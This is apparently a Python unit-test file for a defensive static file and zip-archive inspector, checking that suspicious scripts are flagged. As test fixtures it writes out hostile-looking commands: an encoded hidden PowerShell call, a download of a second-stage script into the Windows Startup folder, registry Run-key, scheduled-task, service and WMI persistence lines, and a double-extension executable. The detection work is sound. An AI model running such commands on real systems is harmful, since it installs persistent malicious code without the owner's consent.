"""Tests for Phase 3.4 download intelligence, startup/persistence heuristics, and archive inspection."""

import tempfile
import unittest
import zipfile
from pathlib import Path

from defender_agent.file_inspector import inspect_file_static
from defender_agent.archive_inspector import inspect_zip_archive


class DownloadIntelligenceTests(unittest.TestCase):
    def setUp(self):
        self.tmp_dir = tempfile.TemporaryDirectory()
        self.base = Path(self.tmp_dir.name)

    def tearDown(self):
        self.tmp_dir.cleanup()

    def _write_temp(self, name: str, content: bytes) -> Path:
        p = self.base / name
        p.write_bytes(content)
        return p

    def test_powershell_startup_folder_obfuscated_and_download_execute(self):
        payload = (
            b"powershell -NoProfile -WindowStyle Hidden -EncodedCommand SQBFAFgA\n"
            b"Invoke-WebRequest -Uri https://example.invalid/stage2.ps1 -OutFile $env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\run.ps1\n"
        )
        p = self._write_temp("updater.ps1", payload)
        result = inspect_file_static(p, "updater.ps1", len(payload))
        ids = {ind["id"] for ind in result["indicators"]}
        self.assertEqual(result["verdict"], "SUSPICIOUS")
        self.assertIn("OBFUSCATED_SCRIPT_PATTERNS", ids)
        self.assertIn("DOWNLOAD_AND_EXECUTE_PATTERN", ids)
        self.assertIn("STARTUP_FOLDER_REFERENCE", ids)

    def test_scheduled_task_and_registry_persistence_detection(self):
        payload = (
            b"@echo off\r\n"
            b"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Updater /t REG_SZ /d calc.exe\r\n"
            b"schtasks /create /tn DefenderCheck /tr C:\\temp\\a.bat /sc onlogon\r\n"
        )
        p = self._write_temp("setup.bat", payload)
        result = inspect_file_static(p, "setup.bat", len(payload))
        ids = {ind["id"] for ind in result["indicators"]}
        self.assertEqual(result["verdict"], "SUSPICIOUS")
        self.assertIn("REGISTRY_PERSISTENCE_REFERENCE", ids)
        self.assertIn("SCHEDULED_TASK_COMMAND", ids)

    def test_service_and_wmi_persistence_detection(self):
        payload = (
            b"sc create MyService binPath= C:\\Windows\\Temp\\svc.exe start= auto\n"
            b"Register-CimIndicationEvent -ClassName __EventFilter\n"
        )
        p = self._write_temp("helper.ps1", payload)
        result = inspect_file_static(p, "helper.ps1", len(payload))
        ids = {ind["id"] for ind in result["indicators"]}
        self.assertEqual(result["verdict"], "SUSPICIOUS")
        self.assertIn("SERVICE_OR_WMI_PERSISTENCE", ids)

    def test_legitimate_startup_named_executable_stays_clean(self):
        pe_header = b"MZ" + b"\x00" * 128
        p = self._write_temp("startup_installer.exe", pe_header)
        result = inspect_file_static(p, "startup_installer.exe", len(pe_header))
        ids = {ind["id"] for ind in result["indicators"]}
        self.assertIn("STARTUP_FILENAME_PATTERN", ids)
        self.assertEqual(result["verdict"], "CLEAN")

    def test_archive_startup_script_and_double_extension(self):
        zip_path = self.base / "bundle.zip"
        with zipfile.ZipFile(zip_path, "w") as zf:
            zf.writestr("startup_helper.ps1", "Write-Output 'test'")
            zf.writestr("invoice.pdf.exe", b"MZ\x00\x00")
        indicators = inspect_zip_archive(zip_path, zip_path.stat().st_size)
        ids = {ind["id"] for ind in indicators}
        self.assertIn("ARCHIVE_STARTUP_SCRIPT", ids)
        self.assertIn("ARCHIVE_DOUBLE_EXTENSION", ids)
        self.assertIn("DANGEROUS_ARCHIVE_CONTENTS", ids)


if __name__ == "__main__":
    unittest.main()
